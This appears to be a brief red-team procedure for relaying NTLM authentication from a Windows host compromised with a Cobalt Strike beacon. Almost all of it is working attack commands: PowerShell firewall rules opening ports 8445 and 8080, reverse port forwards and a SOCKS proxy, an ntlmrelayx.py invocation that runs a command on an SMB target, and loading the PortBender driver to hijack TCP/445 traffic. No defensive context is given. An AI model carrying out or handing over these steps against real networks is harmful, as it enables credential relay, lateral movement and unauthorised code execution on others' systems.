1. obtain a beacon as SYSTEM
2. allow ports 8445 and 8080 inbound on the firewall

```
powershell New-NetFirewallRule -DisplayName "8445" -Direction Inbound -Protocol TCP -Action Allow -LocalPort 8445
powershell New-NetFirewallRule -DisplayName "8080" -Direction Inbound -Protocol TCP -Action Allow -LocalPort 8080
```

3. configure rportfwd

```
rportfwd 8080 localhost 80
rportfwd 8445 localhost 445
```

4. setup socks proxy 

```
socks 1080
```

5. Configure proxychains to use the socks proxy 
6. run ntlmrelay

```
proxychains ntlmrelayx.py -t smb://<target> -smb2support --no-http-server --no-wcf-server -c <command>
```
7. Upload PortBender https://github.com/praetorian-inc/PortBender to the C:\Windows\system32\drivers folder and load PortBender.cna within Cobalt Strike > Script Manager 
8. Use portbender to redirect traffic from TCP/445 to TCP/8445

`PortBender redirect 445 8445`

